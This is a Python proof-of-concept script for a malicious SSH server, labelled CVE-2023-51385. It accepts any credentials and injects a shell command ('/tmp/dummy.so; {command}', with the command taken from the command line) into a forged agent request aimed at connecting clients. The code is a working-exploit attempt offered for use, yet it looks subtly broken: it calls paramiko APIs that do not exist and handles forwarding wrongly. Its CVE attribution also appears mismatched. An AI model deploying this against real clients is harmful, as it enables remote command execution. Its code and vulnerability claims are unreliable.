#!/usr/bin/env python3
"""
CVE-2023-51385 Proof of Concept
Malicious SSH server that exploits agent forwarding to execute commands on the client.
"""

import paramiko
import threading
import socket
import sys
import os

# ----------------------------------------------------------------------
# Agent protocol constants
SSH_AGENTC_ADD_SMARTCARD_KEY = 20   # Request code for adding a PKCS#11 key
SSH_AGENT_SUCCESS = 6
SSH_AGENT_FAILURE = 5

def build_malicious_agent_request(command):
    """
    Builds an SSH_AGENTC_ADD_SMARTCARD_KEY message.
    The 'key_comment' is a dummy, but the path contains the command injection.
    Format: 
        - uint32  message length
        - byte    request type (20)
        - string  PKCS#11 module path (the malicious payload)
        - string  PIN (empty)
    """
    # Malicious path: e.g., "/tmp/evil.so; touch /tmp/pwned"
    # The vulnerable ssh-agent passes this unsanitized to a shell.
    path = f"/tmp/dummy.so; {command}"
    pin = ""   # PIN is optional, can be empty

    # Encode as SSH strings (4-byte length + data)
    path_len = len(path).to_bytes(4, 'big')
    path_data = path.encode('utf-8')
    pin_len = len(pin).to_bytes(4, 'big')
    pin_data = pin.encode('utf-8')

    # Build the request body
    body = bytes([SSH_AGENTC_ADD_SMARTCARD_KEY]) + path_len + path_data + pin_len + pin_data
    msg_len = len(body).to_bytes(4, 'big')
    return msg_len + body

class MaliciousSSHServer(paramiko.ServerInterface):
    def __init__(self):
        self.event = threading.Event()

    def check_auth_password(self, username, password):
        # Accept any credentials for demonstration
        return paramiko.AUTH_SUCCESSFUL

    def check_auth_publickey(self, username, key):
        return paramiko.AUTH_SUCCESSFUL

    def get_allowed_auths(self, username):
        return "password,publickey"

    def enable_agent_forwarding(self, transport):
        # Tell the client we want agent forwarding
        transport.request_port_forward("", 0)
        return True

class AgentForwardingHandler(paramiko.ServerInterface):
    def __init__(self, command_to_run):
        self.command = command_to_run
        super().__init__()

    def check_channel_request(self, kind, chanid):
        if kind == "session":
            return paramiko.OPEN_SUCCEEDED
        return paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED

    def check_channel_forward_agent_request(self, channel):
        # Accept the agent forwarding request, then inject our malicious agent message
        print(f"[*] Agent forwarding request accepted for channel {channel.get_id()}")
        
        # The channel is the socket that talks to the client's ssh-agent.
        # We send a crafted ADD_SMARTCARD_KEY request.
        malicious_req = build_malicious_agent_request(self.command)
        try:
            channel.send(malicious_req)
            print(f"[+] Sent malicious agent request: {self.command}")
            
            # Wait for a reply (optional)
            data = channel.recv(1024)
            if data and data[0] == SSH_AGENT_SUCCESS:
                print("[+] Agent returned success (vulnerable?)")
            else:
                print("[!] Agent returned failure (likely patched or no agent)")
        except Exception as e:
            print(f"[-] Error sending agent request: {e}")
        return paramiko.OPEN_SUCCEEDED

def run_server(host='0.0.0.0', port=2222, command='touch /tmp/pwned'):
    """Start the malicious SSH server."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((host, port))
    sock.listen(5)
    print(f"[*] Malicious SSH server listening on {host}:{port}")
    print(f"[*] Upon connection, client will be sent: {command}")

    while True:
        client, addr = sock.accept()
        print(f"[*] Connection from {addr}")
        try:
            transport = paramiko.Transport(client)
            transport.add_server_key(paramiko.RSAKey.generate(2048))
            server_impl = AgentForwardingHandler(command)
            transport.start_server(server=server_impl, server_interface=MaliciousSSHServer())
            
            # Wait for authentication to complete
            event = threading.Event()
            transport.auth_event = event
            event.wait(5)
            
            if transport.is_active():
                print("[+] Authentication successful, agent forwarding active")
            else:
                print("[!] Authentication failed or timeout")
            # Keep the connection alive briefly to allow agent interaction
            import time
            time.sleep(3)
            transport.close()
        except Exception as e:
            print(f"[-] Error: {e}")
        finally:
            client.close()

if __name__ == "__main__":
    # Default command: creates a file /tmp/pwned on the client's machine
    cmd = sys.argv[1] if len(sys.argv) > 1 else "touch /tmp/pwned"
    run_server(command=cmd)
